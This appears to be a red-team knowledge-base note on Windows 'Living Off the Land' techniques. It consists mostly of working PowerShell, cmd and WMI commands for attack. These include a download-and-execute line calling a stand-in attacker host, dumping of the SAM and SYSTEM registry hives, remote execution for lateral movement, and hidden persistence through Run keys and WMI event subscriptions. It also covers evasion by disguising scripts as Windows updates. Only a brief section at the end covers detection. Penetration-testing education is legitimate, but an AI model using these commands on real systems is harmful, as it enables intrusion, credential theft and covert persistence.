# Living Off the Land

> **Using Built-in System Tools for Offensive Security Operations**

## 🎯 Overview

"Living Off the Land" (LOTL) is a penetration testing and red team technique that leverages legitimate, built-in operating system tools and utilities to conduct malicious activities. This approach helps attackers blend in with normal system operations and evade detection by security solutions.

## 🏗️ Core Concepts

### What is Living Off the Land?
- **Definition**: Using legitimate system tools for malicious purposes
- **Goal**: Avoid deploying custom malware or suspicious tools
- **Advantage**: Blend in with legitimate administrative activities
- **Detection**: Harder to detect as tools are "trusted" by security systems

### Key Principles
1. **Legitimate Tools**: Use only built-in or commonly installed software
2. **Dual-Use Nature**: Exploit tools that have both legitimate and malicious uses
3. **Minimal Footprint**: Avoid creating new files or obvious artifacts
4. **Memory-Based**: Prefer in-memory execution over disk-based tools

## 🛠️ PowerShell as LOTL Tool

### Why PowerShell is Perfect for LOTL
- **Pre-installed**: Available on all modern Windows systems
- **Powerful**: Full access to .NET Framework and Windows APIs
- **Trusted**: Considered legitimate by most organizations
- **Flexible**: Can perform wide range of offensive operations
- **Memory-based**: Can execute entirely in memory

### PowerShell LOTL Advantages
```powershell
# No file drops needed - execute from memory
IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/script.ps1')

# Access system APIs directly
[System.Diagnostics.Process]::Start("cmd.exe", "/c whoami")

# Built-in network capabilities
Test-Connection -ComputerName target.com
```

## 🔧 Common LOTL Tools and Techniques

### 1. **Windows Built-in Tools**

#### Command Prompt and Batch
```cmd
# System enumeration
systeminfo
whoami /all
net user
net group "Domain Admins" /domain

# Network discovery
ping target.com
nslookup target.com
netstat -an
```

#### Windows Management Instrumentation (WMI)
```powershell
# System information
Get-WmiObject -Class Win32_OperatingSystem
Get-WmiObject -Class Win32_ComputerSystem

# Process execution
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList "cmd.exe /c whoami"

# Remote execution
Invoke-WmiMethod -ComputerName target -Class Win32_Process -Name Create -ArgumentList "powershell.exe"
```

#### Windows PowerShell
```powershell
# File operations
Get-Content C:\sensitive\file.txt
Copy-Item source.txt destination.txt

# Registry operations
Get-ItemProperty "HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"

# Network operations
Invoke-WebRequest -Uri http://target.com -OutFile page.html
```

### 2. **Administrative Tools**

#### PsExec (Sysinternals)
```cmd
# Remote command execution
psexec \\target -u domain\user -p password cmd.exe

# System-level execution
psexec -s cmd.exe
```

#### WMIC (WMI Command-line)
```cmd
# Process list
wmic process list full

# Service manipulation
wmic service where name="servicename" call stopservice

# Remote execution
wmic /node:target process call create "cmd.exe /c whoami"
```

#### Task Scheduler
```cmd
# Create scheduled task for persistence
schtasks /create /tn "SystemUpdate" /tr "powershell.exe -enc <base64>" /sc onlogon

# Execute task
schtasks /run /tn "SystemUpdate"
```

### 3. **Network Tools**

#### Built-in Network Utilities
```cmd
# Port scanning with telnet
telnet target.com 80

# Network mapping
arp -a
route print
ipconfig /all
```

#### PowerShell Network Cmdlets
```powershell
# Port scanning
Test-NetConnection -ComputerName target.com -Port 80

# DNS queries
Resolve-DnsName target.com

# Network shares
Get-SmbShare
```

## 🎯 LOTL Attack Scenarios

### 1. **Initial Access and Reconnaissance**
```powershell
# Domain enumeration using built-in tools
$domain = $env:USERDOMAIN
net group "Domain Controllers" /domain
net accounts /domain

# Network discovery
$network = "192.168.1"
1..254 | ForEach-Object {
    $ip = "$network.$_"
    if (Test-Connection -ComputerName $ip -Count 1 -Quiet) {
        Write-Host "$ip is alive"
    }
}
```

### 2. **Credential Harvesting**
```powershell
# Extract cached credentials using built-in tools
reg query "HKLM\SECURITY\Cache" 2>nul

# Dump SAM database
reg save HKLM\SAM C:\temp\sam
reg save HKLM\SYSTEM C:\temp\system

# PowerShell credential extraction
$cred = Get-Credential
$cred.GetNetworkCredential().Password
```

### 3. **Lateral Movement**
```powershell
# WMI-based lateral movement
$computer = "target.domain.com"
$command = "powershell.exe -enc <base64_payload>"

Invoke-WmiMethod -ComputerName $computer -Class Win32_Process -Name Create -ArgumentList $command

# PowerShell remoting
Enter-PSSession -ComputerName target.domain.com
Invoke-Command -ComputerName target.domain.com -ScriptBlock {whoami}
```

### 4. **Persistence**
```powershell
# Registry persistence
$payload = "powershell.exe -W Hidden -enc <base64>"
Set-ItemProperty -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "Updater" -Value $payload

# WMI persistence
$filter = Set-WmiInstance -Class __EventFilter -Arguments @{Name="SystemUpdate"; EventNameSpace="root\cimv2"; QueryLanguage="WQL"; Query="SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfRawData_PerfOS_System'"}

$consumer = Set-WmiInstance -Class CommandLineEventConsumer -Arguments @{Name="SystemUpdate"; ExecutablePath="powershell.exe"; CommandLineTemplate="-W Hidden -enc <base64>"}
```

## 🛡️ Detection Evasion

### Blending with Normal Activity
```powershell
# Use legitimate-looking process names and arguments
Start-Process powershell.exe -ArgumentList "-W Hidden -Command Get-Date" -WindowStyle Hidden

# Mimic legitimate administrative scripts
# Use common PowerShell modules and cmdlets
Import-Module ActiveDirectory
Get-ADUser -Filter *
```

### Avoiding Suspicious Indicators
```powershell
# Avoid obvious attack indicators
# Use built-in compression instead of custom packers
$compressed = [System.IO.Compression.GzipStream]::new($stream, [System.IO.Compression.CompressionMode]::Compress)

# Use legitimate file paths and names
$script = "$env:TEMP\WindowsUpdate.ps1"
```

## 📋 LOTL Detection and Mitigation

### Detection Strategies
1. **Behavioral Analysis**: Monitor for unusual usage patterns
2. **Command-line Auditing**: Log and analyze process creation
3. **Network Monitoring**: Detect unusual network patterns
4. **Privilege Escalation**: Monitor for elevation attempts

### Defensive Measures
```powershell
# Enable PowerShell logging
Set-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Name "EnableScriptBlockLogging" -Value 1

# Configure WMI auditing
auditpol /set /subcategory:"Other Object Access Events" /success:enable /failure:enable
```

## 🔗 Related Topics

- **[[PowerShell for Pentesters]]** - PowerShell as primary LOTL tool
- **[[PowerSploit Module]]** - Advanced PowerShell exploitation framework
- **[[WMI Attacks]]** - Windows Management Instrumentation techniques
- **[[PowerShell Remoting]]** - Remote PowerShell execution
- **[[Fileless Attacks]]** - Memory-based attack techniques

## 📚 LOTL Tools Reference

### Windows Built-in Tools
- **PowerShell**: Scripting and automation
- **WMI/WMIC**: System management and remote execution
- **PsExec**: Remote process execution
- **Task Scheduler**: Persistence and scheduling
- **Registry Editor**: Configuration and persistence
- **Netsh**: Network configuration and tunneling
- **BITSAdmin**: File transfer utility

### Third-party Legitimate Tools
- **Sysinternals Suite**: Advanced system utilities
- **7-Zip**: File compression and extraction
- **WinRAR**: Archive management
- **Remote Desktop**: Remote system access
- **Browser**: Web-based attacks and downloads

## 🏷️ Tags

#living-off-the-land #lotl #powershell #legitimate-tools #evasion #stealth #built-in-tools

---

**Previous**: [[01 - Introduction to PowerShell]]  
**Next**: [[PowerShell for Pentesters]]
